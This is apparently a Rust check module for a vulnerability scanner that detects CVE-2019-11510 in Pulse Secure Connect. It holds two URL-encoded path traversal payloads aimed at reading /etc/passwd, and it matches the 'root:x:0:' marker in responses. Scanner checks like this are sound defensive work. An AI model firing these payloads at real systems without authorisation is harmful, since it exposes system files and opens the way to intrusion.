use crate::checks::{probe_paths, Check, Meta, RunContext};
use crate::verdict::CheckResult;

pub struct PulseTraversal;

static META: Meta = Meta {
    id: "cve-2019-11510",
    cve: "CVE-2019-11510",
    title: "Pulse Secure Connect arbitrary file read",
    description: "Probes published dana-ws and dana-na traversal paths and looks for the passwd marker in responses.",
};

fn paths() -> Vec<String> {
    vec![
        "/dana-ws/saml20.ws/..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd".to_string(),
        "/dana-na/auth/url/default/..%2f..%2f..%2f..%2f..%2fetc%2fpasswd".to_string(),
    ]
}

impl Check for PulseTraversal {
    fn id(&self) -> &'static str {
        META.id
    }

    fn cve(&self) -> &'static str {
        META.cve
    }

    fn title(&self) -> &'static str {
        META.title
    }

    fn description(&self) -> &'static str {
        META.description
    }

    fn run(&self, ctx: &RunContext) -> CheckResult {
        probe_paths(ctx, &META, &paths(), &["root:x:0:"])
    }
}
